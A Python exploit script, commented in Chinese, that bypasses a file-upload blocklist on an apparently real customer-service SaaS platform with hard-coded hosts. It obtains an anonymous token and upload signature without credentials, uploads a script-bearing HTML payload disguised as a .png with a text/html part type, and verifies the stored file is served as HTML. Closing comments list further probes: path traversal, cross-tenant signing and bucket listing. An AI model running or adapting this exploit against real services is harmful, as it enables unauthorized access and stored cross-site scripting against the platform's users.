#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""上传后缀黑名单绕过：保持白名单后缀(.png)，把 multipart part 的 Content-Type 改成 text/html。
判据：回读对象的 Content-Type 与投递的 part 头一致、无 nosniff、body md5 与投递字节相同。
本例：OCS 客服 SaaS 零凭据上传叶（公开访客 key -> 匿名 tk -> 零凭据 sn/et）。
"""
import hashlib, json, sys, time
import requests

requests.packages.urllib3.disable_warnings()

API   = "https://haha.nextapistep.xyz"
KEY   = "<站点前端公开访客 key，须现取>"
CIDS  = "1307"
READ  = ["77bfi.bppcrtptxynuxusd.in", "o19p8.bppcrtptxynuxusd.in"]

S = requests.Session()
S.trust_env = False          # 关键：平台/系统代理会 SSL EOF 造成全阴性假结果
S.verify = False
S.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0 Safari/537.36"})

# 1) 零凭据取匿名访客会话
r = S.post(f"{API}/api/v1/v/init?key={KEY}", json={"cid": KEY},
           headers={"Content-Type": "application/json; charset=UTF-8"}, timeout=25)
d = r.json()["data"]
cid, tk = d["cp"]["id"], d["tk"]
print("init", r.status_code, len(r.content), "cid=", cid, "fs=", d.get("fs"))

# 2) 零凭据取上传签名
r = S.get(f"{API}/api/v1/v/oss/sign?cid={cid}", headers={"x-v-token": tk}, timeout=25)
sg = r.json()["data"]
print("sign", r.status_code, sg["ul"], "sn=", sg["sn"][:16] + "...")

# 3) 投递：白名单后缀 + 攻击者指定的 part Content-Type
BODY = b"<html><head><title>probe</title></head><body><script>document.title='xss_probe'</script>X</body></html>"
FN   = "qa_probe_ct.png"
CTYPE = "text/html"          # ← 关键：后缀黑名单只看 fn，不看这里

bnd = "----WebKitFormBoundaryProbe"
parts = []
for k, v in (("cid", str(cid)), ("dir", "c-chat"), ("og", "1"), ("fn", FN), ("fg", "0")):
    parts.append(f"--{bnd}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n".encode())
parts.append(f"--{bnd}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{FN}\"\r\n"
             f"Content-Type: {CTYPE}\r\n\r\n".encode() + BODY + b"\r\n")
parts.append(f"--{bnd}--\r\n".encode())

up = S.post(f"https://{sg['ul']}/api/v1/f/wj/pro-tr",
            headers={"Content-Type": f"multipart/form-data; charset=UTF-8; boundary={bnd}",
                     "sign": sg["sn"], "expTime": str(sg["et"]), "If-None-Match": "*"},
            data=b"".join(parts), timeout=30)
print("upload", up.status_code, up.text[:200])
url = (up.json().get("data") or {}).get("url")
if not url:
    sys.exit("未受理（检查是否打到了 /tr 而非 /pro-tr、或后缀被黑名单拦）")

# 4) 回读验证 MIME 与字节
time.sleep(2)
for h in READ:
    try:
        g = S.get(f"https://{h}{url}", timeout=25)
        print(json.dumps({"host": h, "status": g.status_code, "len": len(g.content),
                          "ctype": g.headers.get("Content-Type"),
                          "nosniff": g.headers.get("X-Content-Type-Options"),
                          "cors": g.headers.get("Access-Control-Allow-Origin"),
                          "server": g.headers.get("Server"),
                          "md5_ok": hashlib.md5(g.content).hexdigest() == hashlib.md5(BODY).hexdigest()},
                         ensure_ascii=False))
    except Exception as e:
        print(h, "ERR", type(e).__name__, e)
    time.sleep(1)

# 5) 必做阴性对照：同主机改写一位的键应 403，排除通配
try:
    neg = url[:-5] + "zz.png"
    g = S.get(f"https://{READ[0]}{neg}", timeout=20)
    print("negative-control", neg, g.status_code, len(g.content))
except Exception as e:
    print("negative-control ERR", e)

# 边界（本家族实测）：
#  · 后缀黑名单：.html/.svg/.txt/.php/无后缀/"x.png."/"x.png " → 30001 文件黑名单
#  · dir 表单字段不被消费（12 档均回 /ichat/<服务端日期>/<fn>）
#  · fn 的 ../ 只成字面键（须 %2e%2e 编码回读、未编码归一化后 403），不能跨桶前缀
#  · 跨租户 cid → 30003 签名失败；同键二写 → code:500（无覆盖写）
#  · ?list-type=2 / ?acl / 匿名 PUT → 403（无列举、无桶写）
#  · 业务域不反代 /ichat/*（前端 404 nginx、API 主机零字节）⇒ 非同源 stored XSS